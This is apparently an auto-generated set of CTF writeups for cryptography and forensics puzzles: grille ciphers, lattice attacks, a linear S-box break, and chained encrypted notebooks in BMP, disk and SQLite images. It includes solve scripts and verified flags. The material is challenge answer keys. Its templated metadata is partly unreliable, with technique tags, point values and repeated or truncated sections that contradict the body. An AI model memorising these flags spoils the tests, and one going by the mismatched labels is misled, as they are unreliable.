## Core Approach
#### Challenge Overview `Salt Lake Cipher` is a three-stage chained cryptanalytic puzzle: 1. Stage 1 — Outer Laboratory Notebook (`A01`–`A44` → Page 45): 44 sequential mathematical/cryptanalytic puzzles encrypted under an HMAC-SHA256 counter-mode stream cipher. Each page's key is `SHA256(canonical_json(prev_result))`. Page 45 reveals an ASCII archive token used to decrypt and zlib-inflate `sealed_archive` into `Salt Lake Cipher.json` (106,681 bytes). 2. Stage 2 — FC9 Instrument Dispatch Recovery: Inside `Salt Lake Cipher.json`, a noisy arithmetic bench and two noisy evaluation streams encode a symmetric sum $S(x)$ and product $M(x)$ of two degree-9 polynomials over an unknown prime field $\m

## Key Steps
1. Challenge Description: > Salt Lake Cipher > 150 > Author: jasuskixd > > In the final days of the Firefly hospital, a researcher concealed a confidential report inside an unusual laboratory note
2. Solution: #### Challenge Overview `Salt Lake Cipher` is a three-stage chained cryptanalytic puzzle: 1. Stage 1 — Outer Laboratory Notebook (`A01`–`A44` → Page 45): 44 sequential ma
3. C. Missing Information: 1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the prompt, but not present in `.user_uploaded/` or the scratch directory. Formatting follo

## Solve Script / Commands
```python
[+] Folio 18.0 (Integer Lifts): 22,-24,29,20,-4,-1,10,-11
[+] Folio 18.1 (Latent Channel): 789|GAGDCDEAGCGAEAGDDCGAGCGAEGAGCBDAGCGAGCBFFCDAEAAGCGGAEGAGAEGAGAEEAGAGAEGEAEGAAEDCDAEEGAGAEEAGCBAEGAEEGGCHCDEAGAEHBFGC

[!!!] FOLIO 19 (TERMINAL FLAG):
BYPASS_CTF{7h3_7ru7h_5urv1v35_7h3_f1r3}
```

## Verified Flag
```text
BYPASS_CTF{7h3_7ru7h_5urv1v35_7h3_f1r3}
```

## Takeaway
1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the prompt, but not present in `.user_uploaded/` or the scratch directory. Formatting followed the exact Markdown template provided in the prompt instructions. 2. Official Challenge Category: Not explicitly stated in the original user request or uploaded JSON; inferred as Cryptography / Mathematical Cryptanalysis. 4. Full Script Inline Listings: `solve.py` (37 KB) and `solve_ac.py` (61 KB) are preserved verbatim on disk in the scratch directory rather than pasted inline in full to keep the writeup readable.

---

### The Broken Compass (Cryptography, Bypass CTF 2026–27)

- **Team:** NotSoSad
- **Category:** Cryptography
- **Points:** 150
- **Difficulty:** Medium
- **Techniques:** VCD / Logic Trace, ELF / Binary RE, SAT / Z3 Solver

## Objective
The Broken Compass is a self-contained offline HTML cryptanalysis workbench (The_Broken_Compass.html, 44,815 bytes) modeling a shattered 20×20 Fleissner turning grille, two conflicting compass dials (WREN vs. MOTH), and three intercepted 20×20 character grids (EMBER, QUARRY, CACHE). An approach-first solve exploits two structural invariants: (1) edge press marks and the REED copper rivet at (0,0) uniquely determine the 7-piece 20×20 jigsaw assembly via backtracking; and (2) the Fleissner 4-orbit invariant (each 4-rotation orbit contains exactly one aperture 'O') uniquely repairs all 25 single-orbit rust scars ('?'). Testing Dial I (WREN) on Burst I confirms CHECK/EMBER-27/ and chains exact rotation/scan parameters through Burst II (ACK/QUARRY-41/) and Burst III (CACHE/9/) to recover BYPASS_CTF{IT_WAS_TURNING_GRILLE_CIPHER_007}.

## Triage & Recon
Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): 20×20 Fleissner Grille Assembly, 4-Orbit Scar Repair & 3-Burst Dial Decoding.
Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.

## Core Approach
Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): 20×20 Fleissner Grille Assembly, 4-Orbit Scar Repair & 3-Burst Dial Decoding.
Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.

## Key Steps
1. Executive Summary: The Broken Compass is a self-contained offline HTML cryptanalysis workbench (The_Broken_Compass.html, 44,815 bytes) modeling a shattered 20×20 Fleissner turning grille, two conflic
2. Grille Assembly & 4-Orbit Invariant Recovery: The journal rules specify that the copper rivet on REED sits at upper-left (0,0), dark 'F' marks belong exclusively on the outer 20×20 frame boundary, and adjacent interior piece e
3. Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): 20×20 Fleissner Grille Assembly, 4-Orbit Scar Repair & 3-Burst Dial Decoding.
4. Lessons Learned & Hardening: Exploit Classical Invariants: Classical turning grilles enforce an exact 1-per-4-orbit aperture invariant that turns missing/damaged cells into deterministic algebraic deductions o

## Verified Flag
```text
BYPASS_CTF{IT_WAS_TURNING_GRILLE_CIPHER_007}
```

## Takeaway
Exploit Classical Invariants: Classical turning grilles enforce an exact 1-per-4-orbit aperture invariant that turns missing/damaged cells into deterministic algebraic deductions once geometry is fixed.
Constraint-Satisfaction Pruning: Ordering backtracking variables by minimum domain size (REED=1 -> ASH/WREN/SILT=4) and pruning orbit violations early collapses a 7-piece 20×20 jigsaw to a single unique solution in milliseconds.
Handshake & Integrity Checks: Always validate known-plaintext handshake headers (CHECK/EMBER-27/, ACK/QUARRY-41/, CACHE/9/) before accepting decoded outputs, eliminating false dials and decoy tokens.

---

### The Last Ration

- **Team:** NotSoSad
- **Category:** Cryptography
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Heap / ROP Pwn

## Objective
> Salt Lake's quarantine zone has fallen silent. Three dispatchers left behind conflicting ration records, and the final shipment never arrived. Hidden among their discrepancies lies the last surviving transmission. > > Flag format: BYPASS{...} Provided Resources: - Archive: `the_last_ration.zip` (uploaded copy: `media_1798356628038_bb22ea96.zip`, 57,667 bytes) containing: - `salt_lake.py` (2,621 bytes) - `quarantine_receipts.json` (115,567 bytes)

## Triage & Recon
Analyzed provided Cryptography artifacts.

## Core Approach
#### Challenge Overview `salt_lake.py` implements a multi-party hidden number problem (HNP) combined with projective ticket aliasing. Three dispatchers share 64 secret 2-byte core values and each holds 8 independent 2-byte local values. Each dispatcher publishes its 72 ticket labels after applying an independent Möbius transformation over $\mathbb{F}_{2^{31}-1}$ and shuffling them, along with 26 truncated linear combinations (receipts) over a distinct 61-bit prime modulus. Aligning the shared tickets via projective cross-ratios and solving a 231-dimensional Kannan embedding lattice with LLL recovers all 64 core byte pairs in dispatcher 0's order, which derives the key to verify and decrypt t

## Key Steps
1. 1. The Last Ration: Points: 200 Author: `jasuskixd`
2. Challenge Description: > Salt Lake's quarantine zone has fallen silent. Three dispatchers left behind conflicting ration records, and the final shipment never arrived. Hidden among their discre
3. Solution: #### Challenge Overview `salt_lake.py` implements a multi-party hidden number problem (HNP) combined with projective ticket aliasing. Three dispatchers share 64 secret 2-
4. C. Missing Information: 1. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was not attached to this conversation. 2. Official Challenge Category: The prompt for The Last Ration did n

## Solve Script / Commands
```python
import json
import random

TAG_FIELD = 2147483647
SCRATCH = "/home/gulshan-yadav/.gemini/antigravity/brain/ece0c1ac-58b3-48f7-bc18-f5452e892df8/scratch"

with open(f"{SCRATCH}/last_ration/quarantine_receipts.json") as f:
    data = json.load(f)

disp = data["dispatchers"]
t0, t1, t2 = disp[0]["tickets"], disp[1]["tickets"], disp[2]["tickets"]

def modinv(x, p=TAG_FIELD):
    return pow(x % p, p - 2, p)

def cross_ratio(x1, x2, x3, x4, p=TAG_FIELD):
    num = ((x1 - x3) * (x2 - x4)) % p
    den = ((x1 - x4) * (x2 - x3)) % p
    return (num * modinv(den, p)) % p

def mobius_from_3(xs, ys, p=TAG_FIELD):
    def to_01inf(p1, p2, p3):
        a = (p2 - p3) % p
        b = (-p1 * a) % p
        c = (p2 - p1) % p
        d = (-p3 * c) % p
        return (a, b, c, d)
    def inv_m(m):
        a, b, c, d = m
        return (d, (-b) % p, (-c) % p, a)
    def mul_m(m1, m2):
        a1, b1, c1, d1 = m1
        a2, b2, c2, d2 = m2
        return (
            (a1*a2 + b1*c2) % p,
            (a1*b2 + b1*d2) % p,
# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS{the_last_ration_off_western_avenue_8d168f7023313690cb5ae2066e48d87c}
```

## Takeaway
1. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was not attached to this conversation. 2. Official Challenge Category: The prompt for The Last Ration did not explicitly state the competition category (only title, points `200`, author `jasuskixd`, and description). 5. Other Challenges: This conversation covers only The Last Ration. A separate `BYPASS_CTF_2026_Recovered_Writeups.md` already exists in the workspace root covering Overlook Milepost from a different session; it was left unmodified.

---

### The Shifting Transmission

- **Team:** NotSoSad
- **Category:** Cryptography
- **Points:** 150
- **Difficulty:** Medium
- **Techniques:** RSA, DSP / Audio, SAT / Z3 Solver

## Objective
> The Shifting Transmission > Points: 150 > Author: 4N5H-007 > > After the outbreak, the relay operators abandoned their last communication station. > > Ten damaged transmission exposures remain in a recovered recording. Their order has been lost, some orientations are uncertain, and most of their symbols are missing. > > The archive preserves one final encrypted transmission. Reassemble the relay's changing key and recover what the survivors were trying to say. > > Everything you need is inside the video. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - `The_Shifting_Transmission.avi` (45,707,214 bytes, workspace folder `/home/gulshan/Downloads/ctf/Shifting Transition`)

## Triage & Recon
Analyzed provided Cryptography artifacts.

## Core Approach
#### Challenge Overview The challenge provides a 65-second Motion JPEG AVI video containing an intro sequence, protocol instructions, ten damaged 5×5 cipher plates ("exposures"), and a 40-character encrypted message. Eight of the ten exposures represent genuine states of a single 5×5 keyed alphabet (`I` and `J` merged as `I`) undergoing a fixed sequence of adjacent row swaps; two exposures are corrupted decoys, and several plates lack an orientation marker. The objective is to identify the 8 valid exposures, orient and order them to reconstruct the full 5×5 master grid, and decrypt the 40-symbol transmission to recover the flag. #### Tools Used - `ls`, `strings` (basic file and embedded-stri

## Key Steps
1. Challenge Description: > The Shifting Transmission > Points: 150 > Author: 4N5H-007 > > After the outbreak, the relay operators abandoned their last communication station. > > Ten damaged trans
2. Solution: #### Challenge Overview The challenge provides a 65-second Motion JPEG AVI video containing an intro sequence, protocol instructions, ten damaged 5×5 cipher plates ("expo
3. Step 1: find column-compatible 8-plate subsets and rotations: names = list(raw_plates.keys()) by_name = { n: [(k, rot(g, k))] if k is not None else [(rk, rot(g, rk)) for rk in range(4)] for n, (g, k) in raw_plates.items() } def comp
4. Step 2: assign the 8 oriented plates to states[0..7]: p_names = [n for n, _, _ in chosen] p_items = [list(g.items()) for _, _, g in chosen] for perm in itertools.permutations(range(8)): master_to_ch, ch_to_master, ok = {}, {
5. Step 3: decrypt ciphertext: ct = 'QYUOYXOFOFROXOGFXPSKNFYFOIFWCNKEUFUOVAKN' pt = [] for idx, ch in enumerate(ct): grid = [master[r] for r in states[(idx // 5) % 8]] for r in range(5): for c in range

## Solve Script / Commands
```python
import itertools

def rot(d, k):
    for _ in range(k % 4):
        d = {(c, 4 - r): ch for (r, c), ch in d.items()}
    return d

def parse_grid(rows):
    return {
        (r, c): ch
        for r, row in enumerate(rows)
        for c, ch in enumerate(row)
        if ch != '.'
    }

raw_plates = {
    'G9': (parse_grid(['Z..W.', '.E...', 'G...C', '.....', '.B...']), 1),
    'M1': (parse_grid(['..B..', '.R...', 'C....', 'I...H', '.....']), None),
    'W2': (parse_grid(['.....', '....N', '.....', '....L', '..XVK']), None),
    'Q3': (parse_grid(['...O.', '...T.', '.X.V.', '.P...', 'L....']), 1),
    'H5': (parse_grid(['..B..', '...A.', 'C..G.', '.T..M', '...Z.']), None),
    'K6': (parse_grid(['...N.', '.....', '...C.', '.E...', '..ZF.']), None),
    'F2': (parse_grid(['.Z...', '.....', '...QP', '...D.', '...B.']), 1),
    'B7': (parse_grid(['.....', 'M..I.', '.....', 'S....', '..B.V']), None),
    'C3': (parse_grid(['O....', '.E...', 'Z....', '...V.', '...YN']), None),
    'D8': (parse_grid(['....Z', '....U', '.V...', 'S....', '....F']), 0),
}

states = [
    [0, 1, 2, 3, 4],
    [1, 0, 2, 3, 4],
    [1, 2, 0, 3, 4],
    [1, 2, 3, 0, 4],
    [1, 2, 3, 4, 0],
    [2, 1, 3, 4, 0],
    [2, 3, 1, 4, 0],
# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{ashes_remember_every_footstep_through_the_snow}
```

## Takeaway
The following items are unavailable from this conversation and should be recovered manually if needed for the final team PDF: 1. Official challenge category label for The Shifting Transmission (not included in the prompt text). 3. Platform submission confirmation showing that `BYPASS_CTF{ashes_remember_every_footstep_through_the_snow}` was accepted by the scoreboard. 4. Original artifact file & extracted PNGs: `/home/gulshan/Downloads/ctf/Shifting Transition` was not accessible at writeup generation time, so if you want to embed the actual PNG images in the final PDF (rather than the evidence placeholders above), re-extract the key frames (`frame_0001.png`, `frame_0050.png`, `frame_0140.png`

---

### The Vaccine Courier (Cryptography, Bypass CTF 2026–27)

- **Team:** NotSoSad
- **Category:** Cryptography
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** Reed-Solomon / ECC, RANSAC

## Objective
The Vaccine Courier packages a multi-layer error-correcting and cryptographic transport problem inside a 139,188-byte binary container (The_Vaccine_Courier.dat / media_1798571959905_ba13bcc4.dat). An approach-first workflow begins with non-destructive container triage: verifying the VAC4 magic header, uint32le payload length (139,180 bytes), SHA-256 digest, and embedded JSON structure (records[0..4] and notebook.pages[1..22]). Decoding all five noisy/encoded records (Hamming(8,4), Affine Boolean, Linear basis, Viterbi convolutional, and F_257 RANSAC) yields the 49-byte token (d8bfe0cff6...5263419e) that seeds a 22-page HMAC-SHA256 + zlib-compressed notebook chain, culminating in intermediate token M2HKUW7ZK3YT3KW7JUUZGHLZ9Y42THJBU6RS9A9V7XBB6DQJ and Page 22 recovery of BYPASS_CTF{50m3wh3r3_83y0nd_7h3_w4ll}.

## Triage & Recon
Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): VAC4 Container Triage, 5 ECC Solvers & 22-Page Notebook Chain.

## Core Approach
Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): VAC4 Container Triage, 5 ECC Solvers & 22-Page Notebook Chain.

## Key Steps
1. Executive Summary: The Vaccine Courier packages a multi-layer error-correcting and cryptographic transport problem inside a 139,188-byte binary container (The_Vaccine_Courier.dat / media_179857195990
2. Record Recovery & Chained Decryption Pipeline: 3.1 Container Triage & Integrity Verification
3. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): VAC4 Container Triage, 5 ECC Solvers & 22-Page Notebook Chain.
4. Lessons Learned & Hardening: Container Integrity Checks: Always validate container magic bytes, explicit length prefixes (uint32le), and SHA-256 digests in read-only mode before parsing embedded JSON or binary

## Verified Flag
```text
BYPASS_CTF{50m3wh3r3_83y0nd_7h3_w4ll}
```

## Takeaway
Container Integrity Checks: Always validate container magic bytes, explicit length prefixes (uint32le), and SHA-256 digests in read-only mode before parsing embedded JSON or binary payloads.
Multi-Stage ECC Validation: Verify each ECC/polynomial decoder (Hamming(8,4), Viterbi, F_257 RANSAC/RS) independently against known syndromes or consensus thresholds before concatenating the 49-byte token.
Authenticated Chaining Guardrails: Authenticate every intermediate link in chained HMAC-SHA256 + zlib pipelines so corrupted shares or padding errors are caught immediately at the failing page.

---

### VANTAGE (Cryptography, 200 pts)

- **Team:** NotSoSad
- **Category:** Cryptography
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** AES-GCM, GF(2) / Linear Algebra, ELF / Binary RE

## Objective
VANTAGE implements a custom 128-bit, 10-round SPN block cipher in CTR mode (cipher.py) and provides a captured nonce plus a 76-byte (4.75-block) ciphertext in output.txt. Although the cipher mimics AES-style architecture—with an 8-bit S-box, GF(2^8) MDS/MixColumns diffusion, round-constant XORs, and a 10-round key schedule—an algebraic audit reveals a fatal flaw: the S-box is defined as _rotl8(gmul(x, 0x03), 1), which is strictly linear over GF(2). With zero nonlinear operations anywhere in the cipher, all 10 rounds collapse into a single GF(2)-affine map E_K(X) = A*X ^ B*K ^ C, allowing immediate decryption of all 76 bytes from the 16-byte known header 'vantage-markets:' and exact 128-bit master key recovery via GF(2) Gauss-Jordan elimination.
2. Cipher Spec Audit (cipher.py & output.txt)
Reviewing cipher.py establishes the exact encryption structure before attempting any cryptanalysis:

## Triage & Recon
Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): GF(2) Linearity Breakdown, KPA Key Cancellation & Gauss-Jordan Key Recovery.
Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.

## Core Approach
Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): GF(2) Linearity Breakdown, KPA Key Cancellation & Gauss-Jordan Key Recovery.
Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.

## Key Steps
1. Executive Summary: VANTAGE implements a custom 128-bit, 10-round SPN block cipher in CTR mode (cipher.py) and provides a captured nonce plus a 76-byte (4.75-block) ciphertext in output.txt. Although 
2. Known-Plaintext Keystream & Key Recovery Workflow: 4.1 Step 1 — Keystream Recovery via Known Header (0 Key Queries)
3. Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): GF(2) Linearity Breakdown, KPA Key Cancellation & Gauss-Jordan Key Recovery.
4. Remediation Notes: Enforce Nonlinear Confusion: Replace GF(2)-linear byte transforms (_rotl8(gmul(x, c), k)) with a genuinely nonlinear S-box (such as finite-field inversion x^(-1) in GF(2^8) followe

## Verified Flag
```text
BYPASS_CTF{4ff1n3_c1ph3r_f4k3_sb0x_l1n34r_br34k_129_qu3r13s}
```

## Takeaway
Enforce Nonlinear Confusion: Replace GF(2)-linear byte transforms (_rotl8(gmul(x, c), k)) with a genuinely nonlinear S-box (such as finite-field inversion x^(-1) in GF(2^8) followed by an affine transform, as in AES) so rounds cannot collapse into A*X ^ B*K ^ C.
Adopt Standard Primitives: Use a standardized, vetted authenticated cipher (AES-GCM or ChaCha20-Poly1305) rather than custom SPN constructions.

---

### When the Network Went Dark

- **Team:** NotSoSad
- **Category:** Cryptography
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL

## Objective
> Decades after the outbreak, an abandoned FEDRA relay network continues to transmit fragmented recordings. The operators are long gone, but something within the corrupted signals has survived. Flag format: `BYPASS{...}` Provided Resources: - `cordyceps.py` - `recovered_signal.json` The files were supplied in `when_the_network_went_dark.zip`.

## Triage & Recon
Inspection of `cordyceps.py` establishes the challenge parameters: The generator creates twelve captures, one for each modulus in `Q`. Each capture contains rows of the form: where `t` is a profile index, `g` is a multiplier, `a` is a 38-element vector, and `b` is a six-element modular observation. The hidden profile is constructed from six small values and derived products: Each profile therefore has thirteen structured entries. The observation equation combines a random 38-dimensional component with a contribution from the structured profile and a 13-by-6 secret matrix. The JSON artifact contains twelve captures and a three-element `transmission` array. The three transmission elements are 

## Core Approach
1. Inspect the generator and capture structure. The supplied files were `cordyceps.py` and `recovered_signal.json`. The generator established the dimensions, modulus list, profile construction, modular observation equation and transmission format. 2. Combine the twelve modular captures. Observations from all twelve moduli were combined into a common lattice. This exploited the shared hidden profile structure across captures rather than treating each modular system independently. Exact lattice basis construction and reduction commands: Unavailable. 3. Apply LLL and recover the shared hidden profile space. LLL lattice reduction was applied to recover the shared profile space. The six canonical

## Key Steps
1. When the Network Went Dark: Points: 200 Author: `jasuskixd` Category: Cryptography — Lattice Reduction
2. Challenge Description: > Decades after the outbreak, an abandoned FEDRA relay network continues to transmit fragmented recordings. The operators are long gone, but something within the corrupte
3. Challenge Overview: The challenge generated twelve modular captures containing noisy linear observations of hidden structured profiles. The objective was to recover the shared hidden profile
4. Tools Used: - Python 3 - Lattice reduction using LLL - SHA-256 - SHAKE-256 - HMAC-SHA256 - JSON serialization Unavailable: The exact LLL implementation/library, version, solver scrip
5. Initial Observations: Inspection of `cordyceps.py` establishes the challenge parameters: The generator creates twelve captures, one for each modulus in `Q`. Each capture contains rows of the f

## Solve Script / Commands
```python
stream = hashlib.shake_256(
    b"radio\x00" + key + nonce
).digest(len(flag))

ciphertext = bytes(a ^ b for a, b in zip(flag, stream))

tag = hmac.digest(
    key,
    b"verify\x00" + nonce + ciphertext,
    "sha256"
)
```

## Verified Flag
```text
BYPASS{the_infection_outlived_the_network_bb44fd920c4bb893a5893dbd70065310}
```

## Takeaway
The recovered flag is: Verification: The computed HMAC-SHA256 exactly matches the authentication tag contained in the transmission. The flag is reported as cryptographically verified, not guessed. Evidence available: - `when_the_network_went_dark.zip` - `cordyceps.py` — challenge generator and cryptographic construction. - `recovered_signal.json` — twelve modular captures and sealed transmission. - The recovered flag and HMAC verification result supplied with the challenge information. Evidence unavailable: - Original successful solver script and complete LLL basis construction. - LLL library/version and exact invocation. - Intermediate recovered profiles and matrices. - Captured terminal ou

---

## Forensics

### A Photograph of Sarah

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** AES-GCM, Lattice / LLL, RSA, GF(2) / Linear Algebra

## Objective
> A Photograph for Sarah > Points: 100 > Author: `jasuskixd` > > Among the belongings left behind in an abandoned house, Joel finds a contact sheet with paired photographs. Several of the exposures look distorted, while others have tiny differences that seem deliberate. Someone used the surviving image record to preserve a message that could not safely be written on paper. > > Flag format: `BYPASS_CTF{...}` Provided Resources:

## Triage & Recon
Analyzed provided Forensics artifacts.

## Core Approach
#### Challenge Overview The objective is to recover a hidden flag from a multi-stage forensic/steganographic BMP file. The image contains an embedded trailing payload (`PHOT4`) holding calibration metadata for 8 paired `19×19` grayscale image panels and a 21-page encrypted notebook (`sealed field notes`). Solving the BMP panels produces the initial 40-byte hex token, which decrypts page 1. Each subsequent page `1..20` is a self-contained algorithmic/forensic puzzle whose exact canonical answer decrypts the next page, culminating in page 21 containing the literal flag. #### Tools Used - Shell utilities: `ls`, `file` - Python 3 standard library: `struct`, `json`, `hashlib`, `hmac`, `base64`, `

## Key Steps
1. Challenge Description: > A Photograph for Sarah > Points: 100 > Author: `jasuskixd` > > Among the belongings left behind in an abandoned house, Joel finds a contact sheet with paired photograph
2. Solution: #### Challenge Overview The objective is to recover a hidden flag from a multi-stage forensic/steganographic BMP file. The image contains an embedded trailing payload (`P
3. C. Missing Information: 1. Official Challenge Category: The original challenge prompt did not specify a category label (e.g., Forensics, Steganography, Misc, or Crypto). Confirm the official cat

## Solve Script / Commands
```python
import json, hashlib, hmac, base64, struct, zlib

with open("phot4.json") as f:
    NB = json.load(f)["notebook"]
SALT = bytes.fromhex(NB["salt"])

def decrypt_and_save(n, prev_answer):
    page = NB["pages"][n-1]
    assert page["number"] == n
    key = hashlib.sha256(prev_answer.encode("utf-8") + SALT).digest()
    ct = base64.b64decode(page["body"])
    ks = bytearray()
    counter = 0
    while len(ks) < len(ct):
        ks.extend(hmac.new(key, struct.pack(">HI", n, counter), hashlib.sha256).digest())
        counter += 1
    pt = zlib.decompress(bytes(a ^ b for a, b in zip(ct, ks)))
    assert hashlib.sha256(pt).hexdigest() == page["sha256"], f"SHA mismatch on page {n}"
    text = pt.decode("utf-8")
    with open(f"page_{n:02d}.txt", "w") as f:
        f.write(text)
    print(f"=== PAGE {n} (len={len(text)}) ===")
    try:
        obj = json.loads(text)
        print("Description:\n", obj.get("description", ""))
        for k, v in obj.items():
            if k in ("description", "evidence"):
                continue
            print(f"  {k}: {v}")
        if "evidence" in obj:
            print("Evidence:")
            for e in obj["evidence"]:
                extra = ""
                if "base64" in e: extra += f" b64={len(e['base64'])}"
                if "json" in e: extra += f" json_keys={list(e['json'].keys()) if isinstance(e['json'], dict) else type(e['json']).__name__}"
                if "text" in e: extra += f" text_len={len(e['text'])}"
# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{4_m3m0ry_7h3_w0rld_c4nn07_3r453}
```

## Takeaway
1. Official Challenge Category: The original challenge prompt did not specify a category label (e.g., Forensics, Steganography, Misc, or Crypto). Confirm the official category from the competition scoreboard. 2. Reference PDF Formatting Check: The message referenced `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`, but that PDF was not attached to this conversation, so exact visual layout/styling could not be compared directly against last year's PDF. 4. Full Stage 19 Canonical Answer: Saved intact on disk at `scratch/ans_19.txt` (1,748 bytes); intentionally referenced rather than pasted inline to keep the writeup readable.

---

### Ashen Testament

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC

## Objective
Provided Resources: - Disk image: `Ashen_Testament.img` (stored locally as `media_1798320775348_949af318.img`) - Size: `2,319,360` bytes (`4,530` sectors × `512` bytes, zero remainder) - SHA-256: `230a93418c5a1c12889c1f7135a2688a4831a8ea935a435fc5baded7737be306` - No external URLs were provided.

## Triage & Recon
Analyzed provided Forensics artifacts.

## Core Approach
#### Challenge Overview `Ashen_Testament.img` is a custom 512-byte-sector forensic disk image containing two sequential layers: 1. Layer 1 (`ASHN2` / `CLK2` / `HIX2` / `PLF2`): A dual-medium, clock-offset, hash-chained record log (with decoy forks and corrupted sectors) that hides a zlib-compressed dispatch token (`DISPATCH-...`). 2. Layer 2 (`PLV4` / `PLX4` / `PLR4`): A 55-stage chained archive where each `PLX4` stream is encrypted by XORing with `SHAKE256("AT"  previous)` and zlib-compressed. Stages 1–54 each contain a `PLR4` bundle of 2 independent technical sub-records (108 sub-records total across 54 stages), covering signal processing, error-correcting codes, finite-field algebra, bina

## Key Steps
1. Challenge Description: Provided Resources: - Disk image: `Ashen_Testament.img` (stored locally as `media_1798320775348_949af318.img`) - Size: `2,319,360` bytes (`4,530` sectors × `512` bytes, z
2. Solution: #### Challenge Overview `Ashen_Testament.img` is a custom 512-byte-sector forensic disk image containing two sequential layers: 1. Layer 1 (`ASHN2` / `CLK2` / `HIX2` / `P
3. C. Missing Information: 3. Standalone Per-Stage Scripts: Stages 1–54 were solved via inline `python3` heredocs rather than saved standalone `.py` files (though `driver.py`, `chain_payload.bin`, 

## Solve Script / Commands
```python
#!/usr/bin/env python3
import struct, zlib, hashlib, json, sys, os
from collections import defaultdict

IMG_PATH = '/home/gulshan/.gemini/antigravity/brain/fcedb636-6126-46dd-b9f8-f2ced5506d7d/.user_uploaded/media_1798320775348_949af318.img'
STATE_PATH = '/home/gulshan/.gemini/antigravity/brain/fcedb636-6126-46dd-b9f8-f2ced5506d7d/scratch/state.json'

_PLX_CACHE = None

def load_plx():
    global _PLX_CACHE
    if _PLX_CACHE is not None:
        return _PLX_CACHE
    data = open(IMG_PATH, 'rb').read()
    n_sec = len(data) // 512
    plx_by_a = defaultdict(dict)
    plx_total_c = {}
    for i in range(n_sec):
        sec = data[i*512:(i+1)*512]
        if sec[:4] != b'PLX4':
            continue
        a, b, c, length = struct.unpack('>HHHH', sec[4:12])
        if 12 + length + 4 > 512:
            continue
        crc = struct.unpack('>I', sec[12+length:12+length+4])[0]
        if crc != (zlib.crc32(sec[:12+length]) & 0xffffffff):
            continue
        plx_by_a[a][b] = sec[12:12+length]
        plx_total_c[a] = c
    _PLX_CACHE = {a: b''.join(plx_by_a[a][b] for b in range(plx_total_c[a])) for a in plx_by_a}
    return _PLX_CACHE

def unpack_stage(seq, prev_str):
    plx = load_plx()
    ct = plx[seq]
    ks = hashlib.shake_256(b'AT' + struct.pack('>I', seq) + prev_str.encode('utf-8')).digest(len(ct))
# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{ashen_testament_f2bb92ca22d2d6683f745cf3da6b7e86}
```

## Takeaway
3. Standalone Per-Stage Scripts: Stages 1–54 were solved via inline `python3` heredocs rather than saved standalone `.py` files (though `driver.py`, `chain_payload.bin`, and `state.json` containing all 55 verified stage inputs are preserved in the scratch directory).

---

### Boston Ash Archive (Forensics, 150 pts, Author: jesuskixd)

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 150
- **Difficulty:** Medium
- **Techniques:** RSA, Reed-Solomon / ECC, SQLite Forensics, SQLi / Web

## Objective
Boston Ash Archive models a burned FEDRA administrative wing archive containing damaged sector fragments, competing revisions, and references to missing records inside Boston_Ash_Archive.sqlite (675,840 bytes). An approach-first forensic workflow preserves the original SQLite artifact in read-only mode while peeling back four encapsulation layers: (1) three nested SQLite volumes recovered sequentially via GF(256) Reed-Solomon error correction, XOR-delta journal reconstruction, and 32 linked RBL7 objects; (2) an HMAC-SHA256 + zlib decryption of sealed_evidence into final.sqlite; (3) a SHA-256-linked journal chain yielding the initial dispatch; and (4) 19 chained PLR4 record pairs (38 forensics/reconstruction sub-challenges) keyed by SHAKE256('BI' || seq || previous_answer) + zlib that unlock Sequence 20 and the final flag.

## Triage & Recon
3.1 Read-Only Triage & Three Nested SQLite Volumes
Forensic hygiene begins by opening Boston_Ash_Archive.sqlite strictly in read-only mode (or working on verified copies) so original timestamps, WAL/journal artifacts, and carved fragments remain untouched. Enumerating all tables, hidden metadata entries, and embedded binary blobs reveals three nested SQLite volumes that must be reconstructed in order:
Volume 1 (GF(256) Reed-Solomon): Damaged archive sectors are repaired using GF(256) Reed-Solomon decoding, restoring a valid SQLite header and page structure for Volume 2.
Volume 2 (XOR-Delta Journal): Volume 2 stores fragmented page updates as XOR-delta journal records alongside decoy/competing revisions. Applying the consistent XOR-delta chain reconstructs Volume 3.

## Core Approach
Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Nested SQLite Volumes, sealed_evidence & 20-Stage PLR4 Chain.
Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.

## Key Steps
1. Executive Summary: Boston Ash Archive models a burned FEDRA administrative wing archive containing damaged sector fragments, competing revisions, and references to missing records inside Boston_Ash_A
2. Step-by-Step Reconstruction Workflow: 3.1 Read-Only Triage & Three Nested SQLite Volumes
